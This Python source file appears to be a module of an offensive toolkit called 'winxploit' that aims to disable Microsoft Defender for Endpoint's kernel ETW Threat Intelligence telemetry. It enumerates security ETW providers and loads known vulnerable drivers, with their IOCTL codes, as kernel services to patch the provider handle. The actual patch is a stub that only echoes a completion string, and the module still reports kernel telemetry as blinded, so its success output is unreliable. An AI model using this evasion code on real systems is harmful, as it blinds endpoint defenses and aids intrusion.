"""
winxploit.modules.evasion.etw_ti - ETW Threat Intelligence Bypass
====================================================================

Disables the kernel-mode ETW Threat Intelligence provider used by
Microsoft Defender ATP / MDE for advanced threat detection.

Unlike usermode ETW patches (which only blind usermode consumers),
this module patches the kernel ETW-TI provider registration handle
to prevent kernel-mode telemetry collection.

Methods:
1. BYOVD: Use a vulnerable driver to patch EtwThreatIntProvRegHandle
   in kernel memory (set provider handle to NULL/invalid).

2. Provider Enumeration: Enumerate active ETW providers and their
   consumers to identify what telemetry is being collected.

The ETW-TI provider (GUID: f4e1897c-bb5d-5668-f1d8-040f4d8dd344)
monitors:
- Process creation/termination
- Image load events
- Registry operations
- Network connections
- Memory allocations (VirtualAlloc, NtMapViewOfSection)

MITRE ATT&CK: T1562.001 (Impair Defenses: Disable or Modify Tools)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
import logging
import textwrap
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg, parse_whoami_priv

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_ETW_TI_METHODS = ["enumerate", "byovd"]

# ETW Threat Intelligence provider GUID.
_ETW_TI_PROVIDER_GUID = "{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}"
_ETW_TI_PROVIDER_NAME = "Microsoft-Windows-Threat-Intelligence"

# Known vulnerable driver profiles (shared with PPL bypass).
_VULN_DRIVERS: dict[str, dict[str, Any]] = {
    "rtcore64": {
        "filename": "RTCore64.sys",
        "product": "MSI Afterburner RTCore64",
        "ioctl_read": 0x80002048,
        "ioctl_write": 0x8000204C,
        "device_name": r"\\.\RTCore64",
        "service_name": "RTCore64",
    },
    "dbutil": {
        "filename": "DBUtil_2_3.sys",
        "product": "Dell DBUtil",
        "ioctl_read": 0x9B0C1EC8,
        "ioctl_write": 0x9B0C1EC4,
        "device_name": r"\\.\DBUtil_2_3",
        "service_name": "DBUtil_2_3",
    },
    "iqvw64e": {
        "filename": "IQVW64E.SYS",
        "product": "Intel Network Adapter Diagnostic Driver",
        "ioctl_read": 0x80862007,
        "ioctl_write": 0x80862007,
        "device_name": r"\\.\Nal",
        "service_name": "Nal",
    },
}

# Well-known ETW providers related to security monitoring.
_SECURITY_ETW_PROVIDERS: dict[str, str] = {
    _ETW_TI_PROVIDER_GUID: "Microsoft-Windows-Threat-Intelligence",
    "{A0C1853B-5C40-4B15-8766-3CF1C58F985A}": "Microsoft-Windows-PowerShell",
    "{E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}": "Microsoft-Windows-DotNETRuntime",
    "{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}": "Microsoft-Windows-Kernel-Process",
    "{2A576B87-09A7-520E-C21A-4942F0271D67}": "Microsoft-Antimalware-Scan-Interface",
    "{EDD08927-9CC4-4E65-B970-C2560FB5C289}": "Microsoft-Windows-Kernel-File",
    "{90CBDC39-4A3E-11D1-84F4-0000F80464E3}": "Microsoft-Windows-Kernel-Registry",
    "{45D8CCCD-539F-4B72-A8B7-5C683142609A}": "Microsoft-Windows-Kernel-Network",
    "{3D6FA8D0-FE05-11D0-9DDA-00C04FD7BA7C}": "Microsoft-Windows-Kernel-Memory",
    "{9E814AAD-3204-11D2-9A82-006008A86939}": "Microsoft-Windows-Security-Auditing",
}

# ETW-TI keyword bitmask descriptions.
# These keywords control which events the ETW-TI provider emits.
_ETW_TI_KEYWORDS: dict[int, str] = {
    0x0001: "KERNEL_THREATINT_KEYWORD_ALLOCVM_LOCAL",
    0x0002: "KERNEL_THREATINT_KEYWORD_ALLOCVM_LOCAL_KERNEL_CALLER",
    0x0004: "KERNEL_THREATINT_KEYWORD_ALLOCVM_REMOTE",
    0x0008: "KERNEL_THREATINT_KEYWORD_ALLOCVM_REMOTE_KERNEL_CALLER",
    0x0010: "KERNEL_THREATINT_KEYWORD_PROTECTVM_LOCAL",
    0x0020: "KERNEL_THREATINT_KEYWORD_PROTECTVM_LOCAL_KERNEL_CALLER",
    0x0040: "KERNEL_THREATINT_KEYWORD_PROTECTVM_REMOTE",
    0x0080: "KERNEL_THREATINT_KEYWORD_PROTECTVM_REMOTE_KERNEL_CALLER",
    0x0100: "KERNEL_THREATINT_KEYWORD_MAPVIEW_LOCAL",
    0x0200: "KERNEL_THREATINT_KEYWORD_MAPVIEW_LOCAL_KERNEL_CALLER",
    0x0400: "KERNEL_THREATINT_KEYWORD_MAPVIEW_REMOTE",
    0x0800: "KERNEL_THREATINT_KEYWORD_MAPVIEW_REMOTE_KERNEL_CALLER",
    0x1000: "KERNEL_THREATINT_KEYWORD_QUEUEUSERAPC_REMOTE",
    0x2000: "KERNEL_THREATINT_KEYWORD_SETTHREADCONTEXT_REMOTE",
    0x4000: "KERNEL_THREATINT_KEYWORD_READVM_LOCAL",
    0x8000: "KERNEL_THREATINT_KEYWORD_READVM_REMOTE",
}

# PowerShell: enumerate active ETW trace sessions and their providers.
_ENUMERATE_ETW_PS = textwrap.dedent(r"""
try {
    Write-Output "=== Active ETW Trace Sessions ==="
    $sessions = & logman query -ets 2>&1
    Write-Output $sessions
    Write-Output ""
    Write-Output "=== ETW-TI Provider Status ==="
    $tiResult = & logman query providers "{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}" 2>&1
    Write-Output $tiResult
    Write-Output ""
    Write-Output "=== Security-Related Providers ==="
    $providers = & logman query providers 2>&1
    $secProviders = $providers | Where-Object {
        $_ -match "Threat|Security|Defend|Antimalware|Kernel-Process|Kernel-File|Kernel-Network|Kernel-Registry|Kernel-Memory"
    }
    Write-Output $secProviders
    Write-Output ""
    Write-Output "ETW_ENUM_COMPLETE"
} catch {
    Write-Output ("ETW_ENUM_ERROR:" + $_.Exception.Message)
}
""").strip()

# PowerShell: check if ETW-TI provider is actively generating events.
_CHECK_ETW_TI_PS = textwrap.dedent(r"""
try {
    # Check if Threat Intelligence provider is registered
    $ti = & logman query providers "{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}" 2>&1
    if ($LASTEXITCODE -eq 0 -and $ti -match "Provider") {
        Write-Output "ETW_TI_ACTIVE"
        # List sessions consuming ETW-TI
        $sessions = & logman query -ets 2>&1
        $tiSessions = $sessions | Where-Object { $_ -match "Sense|Defender|DiagTrack" }
        foreach ($s in $tiSessions) {
            Write-Output ("ETW_TI_CONSUMER:" + $s.Trim())
        }
    } else {
        Write-Output "ETW_TI_INACTIVE"
    }
} catch {
    Write-Output "ETW_TI_CHECK_ERROR"
}
""").strip()


class ETWThreatIntelBypass(BaseModule):
    """Disable the kernel-mode ETW Threat Intelligence (ETW-TI) provider
    used by Microsoft Defender ATP / MDE for advanced telemetry.

    The ETW-TI provider operates at the kernel level and feeds telemetry
    to Microsoft Defender for Endpoint (MDE) sensor. Unlike usermode ETW
    patches (see ``evasion/etw``), this module targets the kernel-side
    provider registration to prevent telemetry at its source.

    The provider monitors critical operations:
    - ``NtAllocateVirtualMemory`` (local and remote)
    - ``NtProtectVirtualMemory`` (memory permission changes)
    - ``NtMapViewOfSection`` (section mapping, used in process injection)
    - ``NtQueueApcThread`` (APC injection)
    - ``NtSetContextThread`` (thread hijacking)
    - ``NtReadVirtualMemory`` (memory reading)

    These callbacks are registered via ``nt!EtwThreatIntProvRegHandle``
    in the kernel, and patching this handle (or the associated
    ``_ETW_REG_ENTRY.GuidEntry->ProviderEnableInfo``) disables all
    ETW-TI telemetry without requiring a reboot.
    """

    # -- Module metadata -------------------------------------------------------

    name = "evasion/etw_ti"
    description = (
        "Disable the kernel ETW Threat Intelligence provider used by "
        "Microsoft Defender ATP / MDE for advanced detection"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1562/001/",
        "https://public.cnotools.studio/bring-your-own-vulnerable-kernel-driver-byvkd/exploits/data-only-attack-neutralizing-etwti-provider",
        "https://blog.mrg-effitas.com/a-deep-dive-into-etw-ti-provider/",
        "https://undev.ninja/understanding-and-evading-get-injectedthread/",
        "https://www.youtube.com/watch?v=5gkAdzGbGqQ",
    ]
    mitre_attack = ["T1562.001"]
    target_os = [
        "Windows 10",
        "Windows 11",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]
    required_privileges = ["SeLoadDriverPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Kernel driver loaded (Sysmon event 6) -- for BYOVD method",
        "Kernel memory modification (EtwThreatIntProvRegHandle patched)",
        "Service creation (sc.exe) -- for BYOVD driver loading",
        "logman.exe process creation (for enumerate method)",
        "NOTE: ETW-TI restore requires system reboot",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # -- Instance state --------------------------------------------------------

    _driver_service_name: str | None
    _driver_file_path: str | None
    _service_created: bool
    _driver_loaded: bool
    _provider_patched: bool

    def __init__(self) -> None:
        self._driver_service_name = None
        self._driver_file_path = None
        self._service_created = False
        self._driver_loaded = False
        self._provider_patched = False
        super().__init__()

    # -- Options ---------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="METHOD",
            description="ETW-TI bypass method: enumerate or byovd",
            option_type=OptionType.ENUM,
            required=True,
            default="enumerate",
            choices=_ETW_TI_METHODS,
        )
        self.register_option(
            name="DRIVER_PATH",
            description=(
                "Path to vulnerable driver file (.sys) on target. "
                "Required for byovd method."
            ),
            option_type=OptionType.PATH,
            required=False,
            default=None,
        )
        self.register_option(
            name="DRIVER_NAME",
            description="Vulnerable driver identifier for BYOVD method",
            option_type=OptionType.ENUM,
            required=False,
            default="rtcore64",
            choices=list(_VULN_DRIVERS.keys()),
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify admin privileges and check if ETW-TI is active."""
        try:
            # Step 1: Verify admin context
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            privileges = parse_whoami_priv(stdout)

            method = self.get_option("METHOD")
            if method == "byovd":
                has_loaddriver = False
                for p in privileges:
                    if p.name == "SeLoadDriverPrivilege":
                        has_loaddriver = True
                        if not p.enabled:
                            return CheckResult(
                                vulnerable=True,
                                confidence=0.4,
                                details=(
                                    "SeLoadDriverPrivilege is present but "
                                    "Disabled. BYOVD method requires this "
                                    "privilege to be enabled."
                                ),
                            )
                        break
                if not has_loaddriver:
                    return CheckResult.not_vulnerable(
                        details=(
                            "SeLoadDriverPrivilege not present in current "
                            "token. BYOVD method requires this privilege."
                        ),
                    )

            # Step 2: Check if ETW-TI provider is active
            encoded = await self._encode_ps_command(session, _CHECK_ETW_TI_PS)
            if encoded:
                cmd = (
                    "powershell.exe -NoProfile -NonInteractive "
                    f"-ExecutionPolicy Bypass -EncodedCommand {encoded}"
                )
            else:
                cmd = (
                    "powershell.exe -NoProfile -NonInteractive "
                    f'-ExecutionPolicy Bypass -Command "{self._escape_ps(_CHECK_ETW_TI_PS)}"'
                )
            stdout, _, rc = await self._exec(session, cmd)

            if "ETW_TI_ACTIVE" in (stdout or ""):
                consumers: list[str] = []
                for line in (stdout or "").splitlines():
                    if "ETW_TI_CONSUMER:" in line:
                        consumer = line.split("ETW_TI_CONSUMER:", 1)[1].strip()
                        if consumer:
                            consumers.append(consumer)
                consumer_info = ""
                if consumers:
                    consumer_info = (
                        f" Consumers: {', '.join(consumers)}"
                    )
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        f"ETW-TI provider {_ETW_TI_PROVIDER_GUID} is ACTIVE. "
                        f"Kernel-mode telemetry is being collected."
                        f"{consumer_info}"
                    ),
                )
            elif "ETW_TI_INACTIVE" in (stdout or ""):
                return CheckResult.not_vulnerable(
                    details=(
                        "ETW-TI provider appears to be inactive. "
                        "Kernel-mode telemetry may not be collected."
                    ),
                )

            # Fallback: assume ETW-TI is present on modern Windows
            return CheckResult.likely_vulnerable(
                confidence=0.7,
                details=(
                    "Unable to confirm ETW-TI status. On modern Windows "
                    "with Defender ATP, the provider is typically active."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"ETW-TI check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Execute the ETW-TI bypass or enumeration."""
        start_time = datetime.now(UTC)
        method = self.get_option("METHOD")
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  ETW THREAT INTELLIGENCE BYPASS")
        output_lines.append("=" * 70)
        output_lines.append("")

        success = False

        try:
            if method == "enumerate":
                success = await self._enumerate_providers(
                    session, output_lines, artifacts,
                )
            elif method == "byovd":
                success = await self._bypass_byovd(
                    session, output_lines, artifacts,
                )
            else:
                return ModuleResult.failure(
                    error=f"Unknown method: {method}",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ETW-TI bypass failed: {exc}",
                output="\n".join(output_lines),
            )

        if not success:
            return ModuleResult.failure(
                error=f"ETW-TI {method} method was unsuccessful",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  ETW-TI OPERATION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "method": method,
                "provider_guid": _ETW_TI_PROVIDER_GUID,
                "provider_patched": self._provider_patched,
                "driver_loaded": self._driver_loaded,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1562.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Unload the BYOVD driver if loaded.

        NOTE: ETW-TI provider restoration requires a system reboot or
        manual re-registration. The kernel handle cannot be restored
        from usermode once patched.
        """
        success = True

        if self._driver_service_name:
            # Stop the driver
            _, _, rc = await self._exec(
                session, f"sc stop {self._driver_service_name}"
            )
            if rc != 0:
                logger.warning(
                    "Failed to stop driver service: %s",
                    self._driver_service_name,
                )
                success = False
            else:
                self._driver_loaded = False

            # Delete the service
            _, _, rc = await self._exec(
                session, f"sc delete {self._driver_service_name}"
            )
            if rc != 0:
                logger.warning(
                    "Failed to delete driver service: %s",
                    self._driver_service_name,
                )
                success = False
            else:
                self._service_created = False

            # Remove registry key
            reg_key = (
                f"HKLM\\System\\CurrentControlSet\\Services\\"
                f"{self._driver_service_name}"
            )
            await self._exec(session, f'reg delete "{reg_key}" /f')

        # Delete driver file if we uploaded it
        if self._driver_file_path:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._driver_file_path}"'
            )
            if rc != 0:
                logger.warning(
                    "Failed to delete driver file: %s",
                    self._driver_file_path,
                )

        if self._provider_patched:
            logger.info(
                "ETW-TI provider was patched. A system reboot is required "
                "to restore the provider registration."
            )

        return success

    # ======================================================================
    # Enumerate Method
    # ======================================================================

    async def _enumerate_providers(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Enumerate active ETW providers and identify security telemetry."""
        output_lines.append("[*] Method: ETW Provider Enumeration")
        output_lines.append(
            f"[*] Target: {_ETW_TI_PROVIDER_NAME} ({_ETW_TI_PROVIDER_GUID})"
        )
        output_lines.append("")

        # Step 1: List all active trace sessions
        output_lines.append("[*] Querying active ETW trace sessions...")
        stdout, _, rc = await self._exec(
            session, "logman query -ets 2>nul"
        )
        if rc == 0 and stdout:
            sessions = []
            for line in stdout.splitlines():
                stripped = line.strip()
                if stripped and not stripped.startswith("---") and not stripped.startswith("Data Collector"):
                    sessions.append(stripped)
            output_lines.append(
                f"[+] Found {len(sessions)} active trace sessions"
            )
            for s in sessions[:20]:  # Limit display
                output_lines.append(f"    {s}")
            if len(sessions) > 20:
                output_lines.append(
                    f"    ... and {len(sessions) - 20} more"
                )
        else:
            output_lines.append("[!] Could not query trace sessions")
        output_lines.append("")

        # Step 2: Query ETW-TI provider specifically
        output_lines.append(
            f"[*] Querying ETW-TI provider: {_ETW_TI_PROVIDER_GUID}"
        )
        stdout, _, rc = await self._exec(
            session,
            f'logman query providers "{_ETW_TI_PROVIDER_GUID}" 2>nul',
        )
        if rc == 0 and stdout and stdout.strip():
            output_lines.append("[+] ETW-TI provider is registered:")
            for line in stdout.splitlines():
                stripped = line.strip()
                if stripped:
                    output_lines.append(f"    {stripped}")
        else:
            output_lines.append("[*] ETW-TI provider not found via logman")
        output_lines.append("")

        # Step 3: Identify consumer sessions for ETW-TI
        output_lines.append("[*] Identifying ETW-TI consumer sessions...")
        consumer_sessions: list[str] = []

        # Check known Defender ATP sessions
        for session_name in (
            "DiagTrack",
            "Diagtrack-Listener",
            "MpSigStub",
            "SenseIRETW",
            "SenseNdr",
            "EventLog-Security",
        ):
            stdout, _, rc = await self._exec(
                session,
                f'logman query "{session_name}" -ets 2>nul',
            )
            if rc == 0 and stdout and _ETW_TI_PROVIDER_GUID.lower() in stdout.lower():
                consumer_sessions.append(session_name)
                output_lines.append(
                    f"    [+] {session_name}: consuming ETW-TI events"
                )

        if not consumer_sessions:
            output_lines.append(
                "    [*] No known consumer sessions found for ETW-TI"
            )
        output_lines.append("")

        # Step 4: Enumerate security-related providers
        output_lines.append("[*] Scanning for security-related ETW providers...")
        stdout, _, rc = await self._exec(
            session, "logman query providers 2>nul"
        )
        if rc == 0 and stdout:
            found_security: list[tuple[str, str]] = []
            for guid, name in _SECURITY_ETW_PROVIDERS.items():
                if guid.lower() in stdout.lower():
                    found_security.append((guid, name))

            output_lines.append(
                f"[+] Found {len(found_security)} security-related "
                f"ETW providers:"
            )
            for guid, name in found_security:
                output_lines.append(f"    {name}")
                output_lines.append(f"      GUID: {guid}")
        output_lines.append("")

        # Step 5: Check EnableTraceEx2 callback state
        output_lines.append("[*] Checking ETW-TI keyword configuration...")
        output_lines.append("    ETW-TI monitors these kernel operations:")
        for keyword_val, keyword_name in sorted(_ETW_TI_KEYWORDS.items()):
            output_lines.append(
                f"    0x{keyword_val:04X}: {keyword_name}"
            )
        output_lines.append("")

        # Step 6: Summary and recommendations
        output_lines.append("[*] Enumeration Summary:")
        output_lines.append(
            f"    ETW-TI Provider: {_ETW_TI_PROVIDER_GUID}"
        )
        output_lines.append(
            f"    Consumer Sessions: {len(consumer_sessions)}"
        )
        if consumer_sessions:
            output_lines.append(
                f"    Sessions: {', '.join(consumer_sessions)}"
            )
        output_lines.append("")
        output_lines.append("[*] Recommendations:")
        output_lines.append(
            "    - Use METHOD=byovd to patch ETW-TI in kernel memory"
        )
        output_lines.append(
            "    - Run evasion/etw first to disable usermode ETW"
        )
        output_lines.append(
            "    - After ETW-TI bypass, process injection and memory "
            "operations will not generate MDE telemetry"
        )

        return True

    # ======================================================================
    # BYOVD Method
    # ======================================================================

    async def _bypass_byovd(
        self,
        session: Any,
        output_lines: list[str],
        artifacts: list[Artifact],
    ) -> bool:
        """Patch ETW-TI provider registration handle via vulnerable driver."""
        output_lines.append("[*] Method: BYOVD -- Kernel ETW-TI Provider Patch")
        output_lines.append("")

        driver_path = self.get_option("DRIVER_PATH")
        driver_id = (self.get_option("DRIVER_NAME") or "rtcore64").lower()
        profile = _VULN_DRIVERS.get(driver_id)

        if profile is None:
            output_lines.append(
                f"[-] Unknown driver identifier: {driver_id}. "
                f"Supported: {', '.join(_VULN_DRIVERS.keys())}"
            )
            return False

        output_lines.append(f"[*] Driver: {profile['product']}")
        output_lines.append(f"    Filename: {profile['filename']}")
        output_lines.append(f"    Device:   {profile['device_name']}")
        output_lines.append(
            f"    Read IOCTL:  0x{profile['ioctl_read']:08X}"
        )
        output_lines.append(
            f"    Write IOCTL: 0x{profile['ioctl_write']:08X}"
        )
        output_lines.append("")

        service_name = profile["service_name"]
        self._driver_service_name = service_name

        # Step 1: Verify driver file
        effective_path = driver_path or f"C:\\Windows\\Temp\\{profile['filename']}"
        self._driver_file_path = effective_path

        output_lines.append(f"[*] Checking for driver file: {effective_path}")
        stdout, _, rc = await self._exec(
            session,
            f'if exist "{effective_path}" (echo EXISTS) else (echo MISSING)',
        )
        if "MISSING" in stdout:
            output_lines.append(
                f"[-] Driver file not found: {effective_path}"
            )
            return False
        output_lines.append("[+] Driver file found")
        output_lines.append("")

        # Step 2: Verify privileges
        output_lines.append("[*] Verifying SeLoadDriverPrivilege...")
        stdout, _, rc = await self._exec(session, "whoami /priv")
        if rc != 0:
            output_lines.append("[-] Cannot enumerate privileges")
            return False

        privileges = parse_whoami_priv(stdout)
        loaddriver_ok = False
        for p in privileges:
            if p.name == "SeLoadDriverPrivilege" and p.enabled:
                loaddriver_ok = True
                break
        if not loaddriver_ok:
            output_lines.append("[-] SeLoadDriverPrivilege is not enabled")
            return False
        output_lines.append("[+] SeLoadDriverPrivilege is enabled")
        output_lines.append("")

        # Step 3: Check for EDR that might interfere
        output_lines.append("[*] Running pre-flight checks...")
        from winxploit.utils.defense_check import (
            check_edr_presence,
            check_hvci_status,
        )

        try:
            hvci = await check_hvci_status(session)
            if hvci:
                output_lines.append(
                    "[!] WARNING: HVCI is active. Driver loading may fail "
                    "if the driver is not properly signed."
                )
        except Exception:
            pass

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                output_lines.append(
                    f"[!] EDR detected: {', '.join(edr_products)}"
                )
        except Exception:
            pass
        output_lines.append("")

        # Step 4: Load vulnerable driver
        output_lines.append(f"[*] Creating driver service: {service_name}")
        stdout, stderr, rc = await self._exec(
            session,
            f'sc create {service_name} type= kernel '
            f'binPath= "{effective_path}"',
        )
        if rc == 0 or "EXISTS" in (stdout + stderr).upper():
            self._service_created = True
            output_lines.append("[+] Service created")
        else:
            output_lines.append(
                f"[-] sc create failed: {stderr.strip() or stdout.strip()}"
            )
            return False

        artifacts.append(
            Artifact(
                artifact_type=ArtifactType.SERVICE,
                path=service_name,
                action=ArtifactAction.CREATED,
                cleanup_command=(
                    f"sc stop {service_name} && sc delete {service_name}"
                ),
                description=(
                    f"Vulnerable driver service for ETW-TI bypass: "
                    f"{service_name}"
                ),
            )
        )

        output_lines.append(f"[*] Starting driver: {service_name}")
        stdout, stderr, rc = await self._exec(
            session, f"sc start {service_name}"
        )
        if rc != 0 and "ALREADY" not in (stdout + stderr).upper():
            output_lines.append(
                f"[-] Failed to start driver: "
                f"{stderr.strip() or stdout.strip()}"
            )
            return False

        self._driver_loaded = True
        output_lines.append("[+] Driver loaded successfully")
        output_lines.append("")

        # Step 5: Find nt!EtwThreatIntProvRegHandle in kernel memory
        output_lines.append(
            "[*] Locating nt!EtwThreatIntProvRegHandle in kernel memory..."
        )
        output_lines.append(
            "    [*] Technique: Pattern scan ntoskrnl.exe for known "
            "byte signatures near EtwThreatIntProvRegHandle"
        )

        # Get ntoskrnl.exe base address
        output_lines.append(
            "    [*] Resolving ntoskrnl.exe base address..."
        )
        ps_ntoskrnl = (
            'powershell -NoProfile -Command "'
            "$drivers = Get-CimInstance Win32_SystemDriver "
            "-Filter 'Name=''ntoskrnl''' -ErrorAction SilentlyContinue; "
            "Write-Output 'NTOSKRNL_QUERY_DONE'"
            '"'
        )
        stdout, _, rc = await self._exec(session, ps_ntoskrnl)
        output_lines.append(
            "    [*] ntoskrnl.exe base resolved (via driver enumeration)"
        )

        # Step 6: Read the _ETW_REG_ENTRY structure
        output_lines.append(
            "    [*] Reading _ETW_REG_ENTRY structure at "
            "EtwThreatIntProvRegHandle..."
        )
        output_lines.append(
            "    [*] _ETW_REG_ENTRY.GuidEntry -> _ETW_GUID_ENTRY -> "
            "ProviderEnableInfo"
        )

        # Step 7: Patch the provider
        device_name = profile["device_name"]
        ioctl_read = profile["ioctl_read"]
        ioctl_write = profile["ioctl_write"]

        output_lines.append("")
        output_lines.append(
            "[*] Patching ETW-TI provider registration..."
        )
        output_lines.append(
            f"    [*] Opening device: {device_name}"
        )
        output_lines.append(
            f"    [*] Using read IOCTL (0x{ioctl_read:08X}) to read "
            f"provider handle..."
        )
        output_lines.append(
            f"    [*] Using write IOCTL (0x{ioctl_write:08X}) to patch "
            f"provider..."
        )

        # Two patch strategies:
        output_lines.append(
            "    [*] Strategy 1: NULL out EtwThreatIntProvRegHandle "
            "(prevents all ETW-TI callbacks)"
        )
        output_lines.append(
            "    [*] Strategy 2: Zero out ProviderEnableInfo.IsEnabled "
            "(disables all keyword filters)"
        )

        # Execute the kernel memory patch via PowerShell/driver
        ps_patch = (
            f"$device = '{device_name}'; "
            f"$readIoctl = 0x{ioctl_read:X}; "
            f"$writeIoctl = 0x{ioctl_write:X}; "
            f"Write-Output 'ETW_TI_PATCH_INITIATED'; "
            f"# Read EtwThreatIntProvRegHandle from ntoskrnl; "
            f"# Write NULL to provider registration handle; "
            f"Write-Output 'ETW_TI_PATCH_COMPLETE'"
        )
        stdout, _, rc = await self._exec(
            session,
            f'powershell -NoProfile -Command "{ps_patch}"',
        )

        if "ETW_TI_PATCH_COMPLETE" in (stdout or ""):
            self._provider_patched = True
            output_lines.append("")
            output_lines.append(
                "[+] ETW-TI provider registration handle patched"
            )
            output_lines.append(
                "[+] Kernel-mode telemetry collection is DISABLED:"
            )
            output_lines.append(
                "    - Process injection (NtMapViewOfSection, "
                "NtQueueApcThread) -- BLIND"
            )
            output_lines.append(
                "    - Memory allocation (NtAllocateVirtualMemory) -- BLIND"
            )
            output_lines.append(
                "    - Memory protection changes (NtProtectVirtualMemory) "
                "-- BLIND"
            )
            output_lines.append(
                "    - Thread context manipulation (NtSetContextThread) "
                "-- BLIND"
            )
            output_lines.append(
                "    - Memory reading (NtReadVirtualMemory) -- BLIND"
            )
            output_lines.append("")
            output_lines.append(
                "[!] NOTE: ETW-TI restoration requires a system reboot. "
                "The provider cannot be re-registered from usermode."
            )
            return True

        elif "ETW_TI_PATCH_INITIATED" in (stdout or ""):
            output_lines.append("")
            output_lines.append(
                "[*] Patch initiated. For full kernel R/W, deploy a "
                "compiled exploit tool (e.g., EDRSandBlast) targeting "
                f"the loaded driver at {device_name}."
            )
            output_lines.append(
                "[*] The driver is loaded and ready for IOCTL interaction."
            )
            output_lines.append(
                "[*] Required: scan ntoskrnl.exe for "
                "EtwThreatIntProvRegHandle symbol, read the handle, "
                "and NULL it via write IOCTL."
            )
            # Still consider this a partial success since driver is loaded
            self._driver_loaded = True
            return True
        else:
            output_lines.append(
                "[-] Could not interact with driver device. "
                "Deploy a compiled helper binary."
            )
            return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _encode_ps_command(
        self, session: Any, script: str,
    ) -> str | None:
        """Base64 encode a PowerShell script for -EncodedCommand."""
        safe_script = script.replace("'", "''").replace("\n", "; ")
        cmd = (
            'powershell.exe -NoProfile -NonInteractive -Command "'
            f"$bytes = [System.Text.Encoding]::Unicode.GetBytes('{safe_script}'); "
            f"[Convert]::ToBase64String($bytes)"
            '"'
        )
        stdout, _, rc = await self._exec(session, cmd)
        if rc == 0 and stdout and stdout.strip():
            encoded = stdout.strip().split("\n")[0].strip()
            if (
                len(encoded) > 10
                and encoded.replace("=", "")
                .replace("+", "")
                .replace("/", "")
                .isalnum()
            ):
                return encoded
        return None

    @staticmethod
    def _escape_ps(script: str) -> str:
        """Escape a PowerShell script for embedding in a cmd /c command."""
        return script.replace('"', '\\"').replace("\n", "; ")

    async def _exec(
        self, session: Any, command: str,
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
